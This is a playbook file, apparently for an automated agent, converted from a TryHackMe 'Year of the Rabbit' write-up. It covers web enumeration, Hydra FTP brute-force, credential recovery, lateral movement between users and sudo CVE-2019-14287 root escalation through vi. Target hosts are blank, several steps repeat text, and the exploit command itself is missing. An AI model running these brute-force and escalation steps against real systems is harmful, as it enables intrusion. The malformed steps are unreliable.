---
id: challenge-year-of-the-rabbit-215db1
name: Year of the Rabbit
description: Time to enter the warren...* A rabbit-themed easy box that chains web enumeration, FTP brute-force, Brainfuck decoding, lateral movement between users, and a classic sudo misconfiguration exploit. Objectives: Obtain user.txt (Task 1) Obtain root.txt (Task 1)
category: web
triggers: [year of the rabbit, general, tryhackme, year, rabbit]
tools: [nmap, gobuster, dirb, burpsuite, curl, wget, strings, file, hydra]
artifacts: [.txt, .png]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-bca371244252
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [dcode]
---
# Year of the Rabbit

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-bca371244252.json` (`TECH-0EA63AF43E14D2C5`)
**Source validation:** `imported`

## When to use

- Year of the Rabbit
- general
- TryHackMe

## Steps

### 1. Nmap

Typical results: Anonymous FTP login is denied — credentials must be discovered elsewhere. HTTP is the logical starting point for the warren.

```bash
nmap -sC -sV
```

### 2. Web — Gobuster

Directory brute-force on the web root: Notable finding: /assets/

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirb/common.txt
```

### 3. `/assets/` — CSS comment leak

Inside style.css, an HTML comment points to a hidden PHP page:

```bash
/sup3r_s3cr3t_fl4g.php
```

### 4. Steganography — `strings` on the PNG

Download the image: Near the end of the output: an FTP username (ftpuser) and a long list of candidate passwords embedded in the file. Save only the password candidates to a wordlist file for Hydra.

```bash
wget http:////Hot_Babe.png
strings Hot_Babe.png
```

**Expected:** output: an FTP username (ftpuser) and a long list of candidate passwords embedded in the file.

### 5. FTP brute-force

Hydra tests the extracted credentials against vsFTPd: Successful login grants FTP access.

```bash
hydra -l ftpuser -P ftp_passwords.txt ftp:// -t 4
```

### 6. FTP — Brainfuck credentials

List and download the file on the server: The file contents are Brainfuck — an esoteric programming language. Decode with an online interpreter (e.g. dcode.fr Brainfuck) to recover SSH credentials for user eli.

```bash
ftp ftpuser@
ls
get Eli\'s_Creds.txt
```

### 7. Initial shell — SSH as eli

On login, a message from root to Gwendoline mentions a *"leet s3cr3t hiding place"*.

```bash
ssh eli@
```

### 8. Locate Gwendoline's password

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
locate s3cr3t
```

### 9. Locate Gwendoline's password (command 2)

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
/usr/games/s3cr3t/.th1s_m3ss4g3_15_f0r_gw3nd0l1n3_0nly!
```

### 10. Locate Gwendoline's password (command 3)

Search for the secret path: Hidden file (example path): Read it — root left Gwendoline's password in plaintext. Switch user: Submit on TryHackMe.

```bash
su gwendoline
cat /home/gwendoline/user.txt
```

### 11. Privilege escalation — CVE-2019-14287 (sudo)

Check sudo permissions: Typical output: Gwendoline can run vi as any user except root — but sudo 1.8.28 and below (here: 1.8.10p3) mishandles user ID -1, treating it as 0 (root). Verify version: Exploit: Inside vi, spawn a root shell: Confirm: Reference: CVE-2019-14287 | GTFOBins — vi

```bash
sudo -l
```

**Expected:** User gwendoline may run the following commands: (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt ... :!/bin/bash

### 12. Privilege escalation — CVE-2019-14287 (sudo) (command 2)

Check sudo permissions: Typical output: Gwendoline can run vi as any user except root — but sudo 1.8.28 and below (here: 1.8.10p3) mishandles user ID -1, treating it as 0 (root). Verify version: Exploit: Inside vi, spawn a root shell: Confirm: Reference: CVE-2019-14287 | GTFOBins — vi

```bash
sudo -V
```

**Expected:** User gwendoline may run the following commands: (ALL, !root) NOPASSWD: /usr/bin/vi /home/gwendoline/user.txt ... :!/bin/bash

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
